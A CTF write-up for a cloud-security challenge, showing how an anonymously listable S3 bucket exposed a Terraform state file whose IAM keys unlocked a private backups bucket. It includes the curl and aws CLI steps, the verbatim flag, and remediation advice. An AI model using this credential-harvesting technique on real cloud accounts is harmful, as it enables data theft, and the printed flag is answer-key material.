# State of Secrets — Writeup

- **Event:** BlackHatIndia CTF
- **Category:** Cloud Security
- **Difficulty:** Easy (150 pts)
- **Flag:** `BlackHatIndia{publ1c_buck3t_pl41nt3xt_st4t3_s1gv4_k3ys_d0n3_d2a3d82b}`

## Scenario

Corvid Logistics serves its marketing site's static files out of a **public** S3
bucket (`corvid-public-assets`). Nightly database dumps live in a second,
locked-down bucket readable only by one IAM service account. Given just an
S3-compatible endpoint (us-east-1), the goal is to enumerate the public bucket
and get into the backups.

Endpoint used as `--endpoint-url`:
`https://l-2acef8fdf9d749f7-16357.cb917a97.tb7.in`

## Steps

### 1. Anonymous bucket listing

The public bucket allowed unauthenticated `ListBucket`:

```
curl -s "$EP/corvid-public-assets?list-type=2"
```

Beyond the marketing assets (`index.html`, `css/site.css`, `img/logo.svg`,
`robots.txt`) it exposed:

```
terraform/prod/terraform.tfstate
terraform/prod/terraform.tfstate.backup
```

`robots.txt` even `Disallow`ed `/terraform/` — a signpost, not a control.

### 2. Secrets in Terraform state

Terraform stores resource attributes in plaintext. Downloading the state file
and grepping revealed:

- The locked bucket's name: `corvid-prod-backups`
- An **active IAM access key** for `svc-backup-reader`:
  - `aws_iam_access_key.backup_reader`
  - id: `[REDACTED_ACCESS_KEY_ID]`
  - secret: `[REDACTED_SECRET_ACCESS_KEY]`

```
curl -s "$EP/corvid-public-assets/terraform/prod/terraform.tfstate" -o tfstate.json
python3 -c "import json; d=json.load(open('tfstate.json')); ..."
```

### 3. Authenticated access to the backups bucket

Using the recovered SigV4 credentials against the same endpoint:

```
export AWS_ACCESS_KEY_ID=<REDACTED_ACCESS_KEY_ID>
export AWS_SECRET_ACCESS_KEY=<REDACTED_SECRET_ACCESS_KEY>
export AWS_DEFAULT_REGION=us-east-1

aws --endpoint-url "$EP" s3 ls s3://corvid-prod-backups/ --recursive
```

```
README.txt
break-glass/flag.txt
orders-prod/2026-11-20/orders.sql.gz
orders-prod/2026-11-21/orders.sql.gz
```

### 4. Read the flag

```
aws --endpoint-url "$EP" s3 cp s3://corvid-prod-backups/break-glass/flag.txt -
```

```
BlackHatIndia{publ1c_buck3t_pl41nt3xt_st4t3_s1gv4_k3ys_d0n3_d2a3d82b}
```

## Root causes & remediation

The flag spells out the kill chain: **public bucket → plaintext state → SigV4 keys**.

- **Public bucket serving state** — Never store Terraform state in a public (or
  any app-reachable) bucket. `robots.txt` is not an access control.
- **Plaintext secrets in state** — Use encrypted remote state (SSE + bucket
  policy, state locking) and keep it out of any publicly listable prefix.
- **Long-lived IAM keys** — Prefer short-lived role credentials (STS / IRSA)
  over static access keys. Rotate and **revoke the exposed
  `svc-backup-reader` key immediately**.
- **Least privilege / defense in depth** — Even if keys leak, scope policies
  tightly and alert on anomalous access to the backups bucket.
